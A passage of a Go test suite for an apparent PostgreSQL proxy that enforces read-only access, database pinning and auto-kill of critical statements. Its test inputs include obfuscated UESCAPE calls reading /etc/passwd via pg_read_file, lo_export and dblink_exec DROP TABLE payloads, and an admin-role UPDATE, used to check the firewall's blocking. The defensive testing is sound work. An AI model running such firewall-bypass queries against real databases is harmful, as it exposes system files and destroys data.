				if mt, _, err := readBackendOrFrontendFrame(u2); err == nil && mt == 'Q' {
					_ = writePGFrame(u2, 'C', []byte("SET\x00"))
					_ = sendReadyForQuery(u2, 'I')
				}
				// Handle first client query by flipping the unsafe ParameterStatus!
				if mt, _, err := readBackendOrFrontendFrame(u2); err == nil && mt == 'Q' {
					_ = writePGFrame(u2, 'S', []byte(tc.param))
					_ = sendReadyForQuery(u2, 'I')
				}
			}()

			reasonCh := make(chan string, 1)
			go func() {
				reason, _ := ServeSession(c2, u1, Options{
					Username: "u",
					Password: []byte("pw"),
					ReadOnly: false,
				})
				reasonCh <- reason
			}()

			var sb bytes.Buffer
			var ver [4]byte
			binary.BigEndian.PutUint32(ver[:], protoVer30)
			sb.Write(ver[:])
			sb.WriteString("user\x00u\x00\x00")
			var sl [4]byte
			binary.BigEndian.PutUint32(sl[:], uint32(sb.Len()+4))
			_, _ = c1.Write(sl[:])
			_, _ = c1.Write(sb.Bytes())

			for {
				mt, _, err := readBackendOrFrontendFrame(c1)
				if err != nil {
					t.Fatalf("startup read failed: %v", err)
				}
				if mt == 'Z' {
					break
				}
			}

			_ = writePGFrame(c1, 'Q', []byte("SELECT 1\x00"))
			// Expect ErrorResponse then EOF/close
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil || mt != 'E' {
				t.Fatalf("expected ErrorResponse on unsafe live ParameterStatus (%s), got mt=%q err=%v", tc.name, mt, err)
			}
			select {
			case reason := <-reasonCh:
				if reason != "ddl_guard_killed" {
					t.Fatalf("expected ddl_guard_killed, got %q", reason)
				}
			case <-time.After(3 * time.Second):
				t.Fatal("timed out waiting for session termination")
			}
		})
	}
}

func TestLoop1FastPathDefaultAllowlistAndDefaultDBPinning(t *testing.T) {
	// P2-1: Vault-scoped DefaultDB pinning rejects cross-DB pivot with SQLSTATE 28000
	t.Run("default_db_pinning_rejects_pivot", func(t *testing.T) {
		c1, c2 := net.Pipe()
		u1, u2 := net.Pipe()
		defer c1.Close()
		defer u2.Close()

		errCh := make(chan error, 1)
		go func() {
			_, err := ServeSession(c2, u1, Options{
				Username:  "analyst",
				Password:  []byte("pw"),
				DefaultDB: "staging_analytics",
				ReadOnly:  true,
			})
			errCh <- err
		}()

		var sb bytes.Buffer
		var ver [4]byte
		binary.BigEndian.PutUint32(ver[:], protoVer30)
		sb.Write(ver[:])
		sb.WriteString("user\x00analyst\x00database\x00prod_billing\x00\x00")
		var sl [4]byte
		binary.BigEndian.PutUint32(sl[:], uint32(sb.Len()+4))
		_, _ = c1.Write(sl[:])
		_, _ = c1.Write(sb.Bytes())

		mt, pl, err := readBackendOrFrontendFrame(c1)
		if err != nil || mt != 'E' {
			t.Fatalf("expected ErrorResponse on DB pivot, got mt=%q err=%v", mt, err)
		}
		if !bytes.Contains(pl, []byte("C28000\x00")) {
			t.Fatalf("expected SQLSTATE 28000 in error payload, got %q", string(pl))
		}
		if serr := <-errCh; serr == nil || !strings.Contains(serr.Error(), "database pivot rejected") {
			t.Fatalf("expected database pivot error, got %v", serr)
		}
	})

	// P0-4: Fast-Path 'F' blocked (non-kill and AutoKillCrit) + unknown frontend msg fails closed
	t.Run("fastpath_block_and_unknown_frontend_fail_closed", func(t *testing.T) {
		c1, c2 := net.Pipe()
		u1, u2 := net.Pipe()
		defer c1.Close()
		defer u2.Close()

		var (
			mu             sync.Mutex
			upstreamSawBad bool
			audited        []string
		)
		go func() {
			defer u2.Close()
			_, _ = readClientStartup(u2)
			var auth0 [4]byte
			_ = writePGFrame(u2, 'R', auth0[:])
			_ = sendReadyForQuery(u2, 'I')
			for {
				mt, _, err := readBackendOrFrontendFrame(u2)
				if err != nil {
					return
				}
				if mt == 'F' || mt == '?' {
					mu.Lock()
					upstreamSawBad = true
					mu.Unlock()
				}
				if mt == 'Q' {
					_ = writePGFrame(u2, 'C', []byte("OK\x00"))
					_ = sendReadyForQuery(u2, 'I')
				}
			}
		}()

		type res struct {
			reason string
			err    error
		}
		resCh := make(chan res, 1)
		go func() {
			r, e := ServeSession(c2, u1, Options{
				Username:     "u",
				Password:     []byte("pw"),
				ReadOnly:     true,
				AutoKillCrit: false,
				OnQuery: func(_ int64, sqlText string, blocked bool, critical bool) {
					mu.Lock()
					defer mu.Unlock()
					if blocked && critical {
						audited = append(audited, sqlText)
					}
				},
			})
			resCh <- res{r, e}
		}()

		var sb bytes.Buffer
		var ver [4]byte
		binary.BigEndian.PutUint32(ver[:], protoVer30)
		sb.Write(ver[:])
		sb.WriteString("user\x00u\x00\x00")
		var sl [4]byte
		binary.BigEndian.PutUint32(sl[:], uint32(sb.Len()+4))
		_, _ = c1.Write(sl[:])
		_, _ = c1.Write(sb.Bytes())
		for {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("startup failed: %v", err)
			}
			if mt == 'Z' {
				break
			}
		}

		// Send fast-path FunctionCall ('F')
		_ = writePGFrame(c1, 'F', []byte{0, 0, 0, 1, 0, 0, 0, 0, 0, 0})
		mt1, pl1, err := readBackendOrFrontendFrame(c1)
		if err != nil || mt1 != 'E' || !strings.Contains(parsePGErrorText(pl1), "FunctionCall") {
			t.Fatalf("expected blocked FunctionCall ErrorResponse, got mt=%q err=%v", mt1, err)
		}
		mt2, _, err := readBackendOrFrontendFrame(c1)
		if err != nil || mt2 != 'Z' {
			t.Fatalf("expected ReadyForQuery after blocked FunctionCall, got mt=%q err=%v", mt2, err)
		}

		// Send unknown frontend message type '?' -> MUST fail closed and return error
		_ = writePGFrame(c1, '?', []byte("junk"))
		mt3, pl3, err := readBackendOrFrontendFrame(c1)
		if err != nil || mt3 != 'E' || !bytes.Contains(pl3, []byte("C08P01\x00")) {
			t.Fatalf("expected protocol error 08P01 on unknown frontend frame, got mt=%q err=%v", mt3, err)
		}

		select {
		case out := <-resCh:
			if out.err == nil || out.reason != "protocol_violation" {
				t.Fatalf("expected protocol_violation error, got reason=%q err=%v", out.reason, out.err)
			}
		case <-time.After(3 * time.Second):
			t.Fatal("timed out waiting for unknown frame termination")
		}

		mu.Lock()
		defer mu.Unlock()
		if upstreamSawBad {
			t.Fatal("upstream MUST NEVER receive 'F' or unknown frontend frames")
		}
		if len(audited) != 1 || audited[0] != "[BLOCKED_FASTPATH_FUNCTION_CALL]" {
			t.Fatalf("expected OnQuery audit for [BLOCKED_FASTPATH_FUNCTION_CALL], got %v", audited)
		}
	})

	// P0-4: Fast-Path 'F' with AutoKillCrit=true kills session immediately
	t.Run("fastpath_autokill_crit", func(t *testing.T) {
		c1, c2 := net.Pipe()
		u1, u2 := net.Pipe()
		defer c1.Close()
		defer u2.Close()

		go func() {
			defer u2.Close()
			_, _ = readClientStartup(u2)
			var auth0 [4]byte
			_ = writePGFrame(u2, 'R', auth0[:])
			_ = sendReadyForQuery(u2, 'I')
			for {
				mt, _, err := readBackendOrFrontendFrame(u2)
				if err != nil {
					return
				}
				if mt == 'Q' {
					_ = writePGFrame(u2, 'C', []byte("SET\x00"))
					_ = sendReadyForQuery(u2, 'I')
				}
			}
		}()

		reasonCh := make(chan string, 1)
		go func() {
			r, _ := ServeSession(c2, u1, Options{
				Username:     "u",
				Password:     []byte("pw"),
				DefaultDB:    "staging_analytics",
				ReadOnly:     true,
				AutoKillCrit: true,
			})
			reasonCh <- r
		}()

		var sb bytes.Buffer
		var ver [4]byte
		binary.BigEndian.PutUint32(ver[:], protoVer30)
		sb.Write(ver[:])
		// Exact matching DefaultDB must be allowed
		sb.WriteString("user\x00u\x00database\x00staging_analytics\x00\x00")
		var sl [4]byte
		binary.BigEndian.PutUint32(sl[:], uint32(sb.Len()+4))
		_, _ = c1.Write(sl[:])
		_, _ = c1.Write(sb.Bytes())
		for {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("startup with matching DefaultDB failed: %v", err)
			}
			if mt == 'Z' {
				break
			}
		}

		_ = writePGFrame(c1, 'F', []byte{0, 0, 0, 1, 0, 0, 0, 0, 0, 0})
		_, _, _ = readBackendOrFrontendFrame(c1)
		select {
		case reason := <-reasonCh:
			if reason != "ddl_guard_killed" {
				t.Fatalf("expected ddl_guard_killed on fast-path FunctionCall with AutoKillCrit, got %q", reason)
			}
		case <-time.After(3 * time.Second):
			t.Fatal("timed out waiting for fast-path AutoKillCrit")
		}
	})
}

func TestLoop1ExtendedQueryPipelineOrderingAndBlockedBatchAudit(t *testing.T) {
	// P1-5a: Pipelined allowed P(SELECT 1), B, E + blocked P(UPDATE), B, E + S must deliver
	// upstream frames (1, 2, D, C) STRICTLY BEFORE synthetic E and single Z (zero interleaving)!
	t.Run("pipeline_ordering_no_interleaving", func(t *testing.T) {
		c1, c2 := net.Pipe()
		u1, u2 := net.Pipe()
		defer c1.Close()
		defer u2.Close()

		go func() {
			defer u2.Close()
			_, _ = readClientStartup(u2)
			var auth0 [4]byte
			_ = writePGFrame(u2, 'R', auth0[:])
			_ = sendReadyForQuery(u2, 'I')

			// Post-auth enforcement Q
			if mt, _, err := readBackendOrFrontendFrame(u2); err == nil && mt == 'Q' {
				_ = writePGFrame(u2, 'C', []byte("SET\x00"))
				_ = sendReadyForQuery(u2, 'I')
			}
			// Read pipelined P, B, E, S from proxy, intentionally sleep 40ms before replying
			// so any uncoordinated synthetic 'E' would race ahead and corrupt wire ordering!
			for {
				mt, _, err := readBackendOrFrontendFrame(u2)
				if err != nil || mt == 'X' {
					return
				}
				if mt == 'S' {
					time.Sleep(40 * time.Millisecond)
					_ = writePGFrame(u2, '1', nil)
					_ = writePGFrame(u2, '2', nil)
					_ = writePGFrame(u2, 'D', []byte{0, 1, 0, 0, 0, 1, '1'})
					_ = writePGFrame(u2, 'C', []byte("SELECT 1\x00"))
					_ = sendReadyForQuery(u2, 'I')
				}
				if mt == 'Q' {
					_ = writePGFrame(u2, 'C', []byte("SELECT 1\x00"))
					_ = sendReadyForQuery(u2, 'I')
				}
			}
		}()

		done := make(chan struct{})
		go func() {
			_, _ = ServeSession(c2, u1, Options{
				Username: "u",
				Password: []byte("pw"),
				ReadOnly: true,
			})
			close(done)
		}()

		var sb bytes.Buffer
		var ver [4]byte
		binary.BigEndian.PutUint32(ver[:], protoVer30)
		sb.Write(ver[:])
		sb.WriteString("user\x00u\x00\x00")
		var sl [4]byte
		binary.BigEndian.PutUint32(sl[:], uint32(sb.Len()+4))
		_, _ = c1.Write(sl[:])
		_, _ = c1.Write(sb.Bytes())
		for {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("startup failed: %v", err)
			}
			if mt == 'Z' {
				break
			}
		}

		// Send pipelined allowed SELECT + blocked UPDATE + Sync
		_ = writePGFrame(c1, 'P', []byte("s1\x00SELECT 1\x00\x00\x00"))
		_ = writePGFrame(c1, 'B', []byte("\x00s1\x00\x00\x00\x00\x00\x00\x00"))
		_ = writePGFrame(c1, 'E', []byte("\x00\x00\x00\x00\x00"))
		_ = writePGFrame(c1, 'P', []byte("s2\x00UPDATE users SET role='admin'\x00\x00\x00"))
		_ = writePGFrame(c1, 'B', []byte("\x00s2\x00\x00\x00\x00\x00\x00\x00"))
		_ = writePGFrame(c1, 'E', []byte("\x00\x00\x00\x00\x00"))
		_ = writePGFrame(c1, 'S', nil)

		var gotOrder []byte
		for {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("pipeline read failed: %v", err)
			}
			gotOrder = append(gotOrder, mt)
			if mt == 'Z' {
				break
			}
		}
		if string(gotOrder) != "12DCEZ" {
			t.Fatalf("expected strict wire order 12DCEZ, got %q", string(gotOrder))
		}

		// Loop 5 (supersedes P1-5c): 'Q' after blocked 'P' must be discarded under virtual
		// ignore_till_sync until Sync ('S') arrives (yielding EZ), after which a subsequent 'Q' yields CZ.
		mixedWriteDone := make(chan struct{})
		go func() {
			defer close(mixedWriteDone)
			_ = writePGFrame(c1, 'P', []byte("s3\x00UPDATE users SET role='admin'\x00\x00\x00"))
			_ = writePGFrame(c1, 'Q', []byte("SELECT 1\x00"))
			_ = writePGFrame(c1, 'S', nil)
		}()
		var mixedOrder []byte
		for {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("post-mixed S read failed: %v", err)
			}
			mixedOrder = append(mixedOrder, mt)
			if mt == 'Z' {
				break
			}
		}
		<-mixedWriteDone
		if string(mixedOrder) != "EZ" {
			t.Fatalf("expected virtual ignore_till_sync EZ for blocked P + Q + S, got %q", string(mixedOrder))
		}

		_ = writePGFrame(c1, 'Q', []byte("SELECT 1\x00"))
		var qOrder []byte
		for {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("post-sync Q read failed: %v", err)
			}
			qOrder = append(qOrder, mt)
			if mt == 'Z' {
				break
			}
		}
		if string(qOrder) != "CZ" {
			t.Fatalf("expected clean CZ on Q after Sync, got %q", string(qOrder))
		}

		_ = writePGFrame(c1, 'X', nil)
		<-done
	})

	// P1-5b: Subsequent 'P' in an already-blocked extended batch MUST STILL be audited & trigger AutoKillCrit!
	t.Run("blocked_batch_still_audits_and_kills_critical_parse", func(t *testing.T) {
		c1, c2 := net.Pipe()
		u1, u2 := net.Pipe()
		defer c1.Close()
		defer u2.Close()

		go func() {
			defer u2.Close()
			_, _ = readClientStartup(u2)
			var auth0 [4]byte
			_ = writePGFrame(u2, 'R', auth0[:])
			_ = sendReadyForQuery(u2, 'I')
			for {
				mt, _, err := readBackendOrFrontendFrame(u2)
				if err != nil {
					return
				}
				if mt == 'Q' {
					_ = writePGFrame(u2, 'C', []byte("SET\x00"))
					_ = sendReadyForQuery(u2, 'I')
				}
			}
		}()

		var (
			mu      sync.Mutex
			audited []string
		)
		reasonCh := make(chan string, 1)
		go func() {
			reason, _ := ServeSession(c2, u1, Options{
				Username:     "u",
				Password:     []byte("pw"),
				ReadOnly:     true,
				AutoKillCrit: true,
				OnQuery: func(_ int64, sqlText string, blocked bool, critical bool) {
					mu.Lock()
					defer mu.Unlock()
					audited = append(audited, sqlText)
				},
			})
			reasonCh <- reason
		}()

		var sb bytes.Buffer
		var ver [4]byte
		binary.BigEndian.PutUint32(ver[:], protoVer30)
		sb.Write(ver[:])
		sb.WriteString("user\x00u\x00\x00")
		var sl [4]byte
		binary.BigEndian.PutUint32(sl[:], uint32(sb.Len()+4))
		_, _ = c1.Write(sl[:])
		_, _ = c1.Write(sb.Bytes())
		for {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("startup failed: %v", err)
			}
			if mt == 'Z' {
				break
			}
		}

		// First Parse is non-critical UPDATE (sets inExtendedBatchBlocked = true);
		// Second Parse in SAME batch (before Sync!) is critical DROP TABLE!
		_ = writePGFrame(c1, 'P', []byte("s1\x00UPDATE users SET role='admin'\x00\x00\x00"))
		_ = writePGFrame(c1, 'P', []byte("s2\x00DROP TABLE users\x00\x00\x00"))

		// Drain ErrorResponse from AutoKillCrit
		_, _, _ = readBackendOrFrontendFrame(c1)

		select {
		case reason := <-reasonCh:
			if reason != "ddl_guard_killed" {
				t.Fatalf("expected ddl_guard_killed on 2nd Parse in blocked batch, got %q", reason)
			}
		case <-time.After(3 * time.Second):
			t.Fatal("timed out waiting for AutoKillCrit on 2nd Parse in blocked batch")
		}

		mu.Lock()
		defer mu.Unlock()
		if len(audited) != 2 {
			t.Fatalf("expected BOTH Parse statements to be audited, got %v", audited)
		}
	})
}

func TestLoop2UnicodeUESCAPECriticalAndSideEffect(t *testing.T) {
	criticalCases := []string{
		`SELECT U&"!0070g_read_file" UESCAPE '!' ('/etc/passwd')`,
		`SELECT U&"!+000070g_read_file" uescape '!' ('/etc/passwd')`,
		`SELECT U&"!0070g_read_file"/* nested /* comment */ */-- line` + "\r" + `UESCAPE` + "\x0b" + `'!'('/etc/passwd')`,
		`SELECT U&"#006co_export" UESCAPE '#' (16384, '/tmp/out')`,
		`SELECT U&"#0064blink_exec" UESCAPE '#' ('host=127.0.0.1', 'DROP TABLE users')`,
		`SELECT U&"'0070g_read_file" UESCAPE '''' ('/etc/passwd')`,
	}
	for _, q := range criticalCases {
		stmts, norm := tokenizeAndNormalizeSQL(q)
		if !isMutatingSQL(q) {
			t.Errorf("expected isMutatingSQL == true for %q (norm=%q)", q, norm)
		}
		if !isCriticalStatements(stmts, norm) {
			t.Errorf("P1 AutoKillCrit bypass: expected isCriticalStatements == true for %q (norm=%q)", q, norm)
		}
		if !reSideEffectFunctions.MatchString(norm) {
			t.Errorf("expected reSideEffectFunctions match for %q (norm=%q)", q, norm)
		}
	}

	// Invalid UESCAPE characters (", hex, whitespace, +, multi-char) must not decode as escape chars,
	// yet MUST still be blocked fail-closed by ReadOnly firewall.
	invalidUESCAPEs := []string{
		`SELECT U&"a0070g_read_file" UESCAPE 'a' ('/etc/passwd')`,
		`SELECT U&"""0070g_read_file" UESCAPE '"' ('/etc/passwd')`,
		`SELECT U&"+0070g_read_file" UESCAPE '+' ('/etc/passwd')`,
		`SELECT U&" 0070g_read_file" UESCAPE ' ' ('/etc/passwd')`,
		`SELECT U&"!0070g_read_file" UESCAPE '!!' ('/etc/passwd')`,
	}
	for _, q := range invalidUESCAPEs {
		if !isMutatingSQL(q) {
			t.Errorf("expected invalid UESCAPE query to still be blocked: %q", q)
		}
		_, norm := tokenizeAndNormalizeSQL(q)
		if strings.Contains(norm, "pg_read_file") {
			t.Errorf("invalid UESCAPE char should not have decoded pg_read_file for %q (norm=%q)", q, norm)
		}
	}

	// End-to-end wire test: U&"!0070g_read_file" UESCAPE '!' triggers AutoKillCrit (`ddl_guard_killed`)
	c1, c2 := net.Pipe()
	u1, u2 := net.Pipe()
	defer c1.Close()
	defer u2.Close()

	go func() {
		defer u2.Close()
		_, _ = readClientStartup(u2)
		var auth0 [4]byte
		_ = writePGFrame(u2, 'R', auth0[:])
		_ = sendReadyForQuery(u2, 'I')
		for {
			mt, _, err := readBackendOrFrontendFrame(u2)
			if err != nil {
				return
			}
			if mt == 'Q' {
				_ = writePGFrame(u2, 'C', []byte("SET\x00"))
				_ = sendReadyForQuery(u2, 'I')
			}
		}
	}()

	reasonCh := make(chan string, 1)
	go func() {
		r, _ := ServeSession(c2, u1, Options{
			Username:     "u",
			Password:     []byte("pw"),
			ReadOnly:     true,
			AutoKillCrit: true,
		})
		reasonCh <- r
	}()

	var sb bytes.Buffer
	var ver [4]byte
	binary.BigEndian.PutUint32(ver[:], protoVer30)
	sb.Write(ver[:])
	sb.WriteString("user\x00u\x00\x00")
	var sl [4]byte
	binary.BigEndian.PutUint32(sl[:], uint32(sb.Len()+4))
	_, _ = c1.Write(sl[:])
	_, _ = c1.Write(sb.Bytes())
	for {
		mt, _, err := readBackendOrFrontendFrame(c1)
		if err != nil {
			t.Fatalf("startup failed: %v", err)
		}
		if mt == 'Z' {
			break
		}
	}

	_ = writePGFrame(c1, 'Q', []byte(`SELECT U&"!0070g_read_file" UESCAPE '!' ('/etc/passwd')`+"\x00"))
	_, _, _ = readBackendOrFrontendFrame(c1)
	select {
	case reason := <-reasonCh:
		if reason != "ddl_guard_killed" {
			t.Fatalf("expected ddl_guard_killed for UESCAPE pg_read_file, got %q", reason)
		}
	case <-time.After(3 * time.Second):
		t.Fatal("timed out waiting for AutoKillCrit on UESCAPE pg_read_file")
	}
}

func TestLoop2SelectIntoDigitIdentExplainAnalyseAndSideEffects(t *testing.T) {
	// Verify digit-leading double-quoted identifiers remain quoted in normalized SQL
	_, normDigit := tokenizeAndNormalizeSQL(`SELECT * INTO "123" FROM users`)
	if strings.Contains(normDigit, " 123 ") {
		t.Fatalf("expected digit-leading double-quoted identifier \"123\" to stay quoted, got norm=%q", normDigit)
	}
	_, normDigitTemp := tokenizeAndNormalizeSQL(`SELECT * INTO TEMP "1t" FROM users`)
	if strings.Contains(normDigitTemp, " 1t ") {
		t.Fatalf("expected digit-leading double-quoted identifier \"1t\" to stay quoted, got norm=%q", normDigitTemp)
	}

	mustBlock := []string{
		// Finding 3: digit-leading quoted identifiers in SELECT ... INTO
		`SELECT * INTO "123" FROM users`,
		`SELECT * INTO TEMP "1t" FROM users`,
		`SELECT * INTO TEMPORARY "9tbl" FROM users`,
		`SELECT * INTO UNLOGGED TABLE "123" FROM users`,
		`SELECT * INTO TEMP TABLE "1t" FROM users`,
		// Finding 4: EXPLAIN ANALYSE (British spelling)
		`EXPLAIN ANALYSE SELECT 1`,
		`EXPLAIN (ANALYSE, BUFFERS) SELECT 1`,
		`EXPLAIN (BUFFERS, ANALYSE TRUE) SELECT * FROM users`,
		// Finding 4: Missing read-only side-effect built-ins
		`SELECT pg_notify('ch', 'payload')`,
		`SELECT pg_wal_replay_pause()`,
		`SELECT pg_wal_replay_resume()`,
		`SELECT pg_xlog_replay_pause()`,
		`SELECT pg_stat_statements_reset()`,
		`SELECT pg_sync_replication_slots()`,
		`SELECT pg_log_standby_snapshot()`,
		`SELECT pg_export_snapshot()`,
	}
	for _, q := range mustBlock {
		if !isMutatingSQL(q) {
			t.Errorf("Loop 2 bypass detected! expected ReadOnly firewall to BLOCK %q", q)
		}
	}

	mustAllow := []string{
		`EXPLAIN (BUFFERS) SELECT 1`,
		`SELECT * FROM pg_stat_statements`,
		`SELECT pg_is_in_recovery()`,
	}
	for _, q := range mustAllow {
		if isMutatingSQL(q) {
			t.Errorf("false positive: expected ReadOnly firewall to ALLOW %q", q)
		}
	}
}

func TestLoop2ExtendedQueryFlushOrderingAndNoDoubleError(t *testing.T) {
	// Finding 2a: Pipelined P("s1", "SELECT 1"), B, E, P("s2", "UPDATE ..."), H, S
	// MUST deliver exact frame order 1, 2, D, C, E, Z (NEVER E before 1, 2, D, C)!
	t.Run("pipelined_flush_after_forwarded_preserves_wire_order", func(t *testing.T) {
		c1, c2 := net.Pipe()
		u1, u2 := net.Pipe()
		defer c1.Close()
		defer u2.Close()

		go func() {
			defer u2.Close()
			_, _ = readClientStartup(u2)
			var auth0 [4]byte
			_ = writePGFrame(u2, 'R', auth0[:])
			_ = sendReadyForQuery(u2, 'I')

			// Post-auth enforcement Q
			if mt, _, err := readBackendOrFrontendFrame(u2); err == nil && mt == 'Q' {
				_ = writePGFrame(u2, 'C', []byte("SET\x00"))
				_ = sendReadyForQuery(u2, 'I')
			}

			// Upstream receives P, B, E, C(barrier), H, S. Buffer replies per PostgreSQL wire protocol
			// and sleep 40ms on H before flushing 1, 2, D, C, 3 so any uncoordinated Flush 'E' would
			// race ahead and corrupt wire order!
			type frame struct {
				mt byte
				pl []byte
			}
			var pending []frame
			for {
				mt, _, err := readBackendOrFrontendFrame(u2)
				if err != nil || mt == 'X' {
					return
				}
				switch mt {
				case 'P':
					pending = append(pending, frame{'1', nil})
				case 'B':
					pending = append(pending, frame{'2', nil})
				case 'E':
					pending = append(pending,
						frame{'D', []byte{0, 1, 0, 0, 0, 1, '1'}},
						frame{'C', []byte("SELECT 1\x00")},
					)
				case 'C':
					pending = append(pending, frame{'3', nil})
				case 'H':
					time.Sleep(40 * time.Millisecond)
					for _, f := range pending {
						_ = writePGFrame(u2, f.mt, f.pl)
					}
					pending = nil
				case 'S':
					for _, f := range pending {
						_ = writePGFrame(u2, f.mt, f.pl)
					}
					pending = nil
					_ = sendReadyForQuery(u2, 'I')
				}
			}
		}()

		done := make(chan struct{})
		go func() {
			_, _ = ServeSession(c2, u1, Options{
				Username: "u",
				Password: []byte("pw"),
				ReadOnly: true,
			})
			close(done)
		}()

		var sb bytes.Buffer
		var ver [4]byte
		binary.BigEndian.PutUint32(ver[:], protoVer30)
		sb.Write(ver[:])
		sb.WriteString("user\x00u\x00\x00")
		var sl [4]byte
		binary.BigEndian.PutUint32(sl[:], uint32(sb.Len()+4))
		_, _ = c1.Write(sl[:])
		_, _ = c1.Write(sb.Bytes())
		for {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("startup failed: %v", err)
			}
			if mt == 'Z' {
				break
			}
		}

		writeDone := make(chan struct{})
		go func() {
			defer close(writeDone)
			_ = writePGFrame(c1, 'P', []byte("s1\x00SELECT 1\x00\x00\x00"))
			_ = writePGFrame(c1, 'B', []byte("\x00s1\x00\x00\x00\x00\x00\x00\x00"))
			_ = writePGFrame(c1, 'E', []byte("\x00\x00\x00\x00\x00"))
			_ = writePGFrame(c1, 'P', []byte("s2\x00UPDATE users SET role='admin'\x00\x00\x00"))
			_ = writePGFrame(c1, 'H', nil)
			_ = writePGFrame(c1, 'S', nil)
		}()

		var gotOrder []byte
		for {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("pipeline read failed: %v", err)
			}
			gotOrder = append(gotOrder, mt)
			if mt == 'Z' {
				break
			}
		}
		if string(gotOrder) != "12DCEZ" {
			t.Fatalf("expected strict wire order 12DCEZ on pipelined Flush, got %q", string(gotOrder))
		}

		<-writeDone
		_ = writePGFrame(c1, 'X', nil)
		<-done
	})

	// Finding 2b: Pipelined batch 2 blocked Parse + Flush (!forwardedInBatch) while batch 1 is still
	// in-flight MUST wait for batch 1's ReadyForQuery ('Z') before emitting synthetic 'E'!
	t.Run("pipelined_flush_without_forwarded_waits_for_prior_batch_Z", func(t *testing.T) {
		c1, c2 := net.Pipe()
		u1, u2 := net.Pipe()
		defer c1.Close()
		defer u2.Close()

		go func() {
			defer u2.Close()
			_, _ = readClientStartup(u2)
			var auth0 [4]byte
			_ = writePGFrame(u2, 'R', auth0[:])
			_ = sendReadyForQuery(u2, 'I')

			if mt, _, err := readBackendOrFrontendFrame(u2); err == nil && mt == 'Q' {
				_ = writePGFrame(u2, 'C', []byte("SET\x00"))
				_ = sendReadyForQuery(u2, 'I')
			}

			for {
				mt, _, err := readBackendOrFrontendFrame(u2)
				if err != nil || mt == 'X' {
					return
				}
				if mt == 'S' {
					time.Sleep(40 * time.Millisecond)
					_ = writePGFrame(u2, '1', nil)
					_ = writePGFrame(u2, '2', nil)
					_ = writePGFrame(u2, 'D', []byte{0, 1, 0, 0, 0, 1, '1'})
					_ = writePGFrame(u2, 'C', []byte("SELECT 1\x00"))
					_ = sendReadyForQuery(u2, 'I')
				}
			}
		}()

		done := make(chan struct{})
		go func() {
			_, _ = ServeSession(c2, u1, Options{
				Username: "u",
				Password: []byte("pw"),
				ReadOnly: true,
			})
			close(done)
		}()

		var sb bytes.Buffer
		var ver [4]byte
		binary.BigEndian.PutUint32(ver[:], protoVer30)
		sb.Write(ver[:])
		sb.WriteString("user\x00u\x00\x00")
		var sl [4]byte
		binary.BigEndian.PutUint32(sl[:], uint32(sb.Len()+4))
		_, _ = c1.Write(sl[:])
		_, _ = c1.Write(sb.Bytes())
		for {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("startup failed: %v", err)
			}
			if mt == 'Z' {
				break
			}
		}

		// Batch 1 (allowed, in-flight) + Batch 2 (blocked immediately + Flush + Sync) pipelined together!
		// Write concurrently since net.Pipe() is unbuffered and proxy waits for Batch 1's Z before reading Batch 2's S.
		writeDone := make(chan struct{})
		go func() {
			defer close(writeDone)
			_ = writePGFrame(c1, 'P', []byte("s1\x00SELECT 1\x00\x00\x00"))
			_ = writePGFrame(c1, 'B', []byte("\x00s1\x00\x00\x00\x00\x00\x00\x00"))
			_ = writePGFrame(c1, 'E', []byte("\x00\x00\x00\x00\x00"))
			_ = writePGFrame(c1, 'S', nil)
			_ = writePGFrame(c1, 'P', []byte("s2\x00UPDATE users SET role='admin'\x00\x00\x00"))
			_ = writePGFrame(c1, 'H', nil)
			_ = writePGFrame(c1, 'S', nil)
		}()

		var gotOrder []byte
		zCount := 0
		for zCount < 2 {
			mt, _, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("pipeline read failed: %v", err)
			}
			gotOrder = append(gotOrder, mt)
			if mt == 'Z' {
				zCount++
			}
		}
		if string(gotOrder) != "12DCZEZ" {
			t.Fatalf("expected strict wire order 12DCZEZ across pipelined batches, got %q", string(gotOrder))
		}

		<-writeDone
		_ = writePGFrame(c1, 'X', nil)
		<-done
	})

	// Finding 5: Upstream already errored ('E') in same blocked pipeline -> client MUST receive
	// exactly ONE 'E' followed by 'Z' (NEVER 'E', 'E', 'Z'), and subsequent batches still emit 'E'.
	t.Run("no_double_error_when_upstream_errored_in_blocked_pipeline", func(t *testing.T) {
		c1, c2 := net.Pipe()
		u1, u2 := net.Pipe()
		defer c1.Close()
		defer u2.Close()

		go func() {
			defer u2.Close()
			_, _ = readClientStartup(u2)
			var auth0 [4]byte
			_ = writePGFrame(u2, 'R', auth0[:])
			_ = sendReadyForQuery(u2, 'I')

			if mt, _, err := readBackendOrFrontendFrame(u2); err == nil && mt == 'Q' {
				_ = writePGFrame(u2, 'C', []byte("SET\x00"))
				_ = sendReadyForQuery(u2, 'I')
			}

			batchNum := 0
			for {
				mt, pl, err := readBackendOrFrontendFrame(u2)
				if err != nil || mt == 'X' {
					return
				}
				switch mt {
				case 'P':
					sql := extractParseSQL(pl)
					if strings.Contains(sql, "nonexistent") {
						_ = sendPGError(u2, "42P01", `relation "nonexistent" does not exist`)
					} else {
						_ = writePGFrame(u2, '1', nil)
					}
				case 'S':
					batchNum++
					_ = sendReadyForQuery(u2, 'I')
					_ = batchNum
				}
			}
		}()

		done := make(chan struct{})
		go func() {
			_, _ = ServeSession(c2, u1, Options{
				Username: "u",
				Password: []byte("pw"),
				ReadOnly: true,
			})
			close(done)
		}()

		var sb bytes.Buffer
		var ver [4]byte
		binary.BigEndian.PutUint32(ver[:], protoVer30)
		sb.Write(ver[:])
		sb.WriteString("user\x00u\x00\x00")
		var sl [4]byte
		binary.BigEndian.PutUint32(sl[:], uint32(sb.Len()+4))
		_, _ = c1.Write(sl[:])
		_, _ = c1.Write(sb.Bytes())
		for {
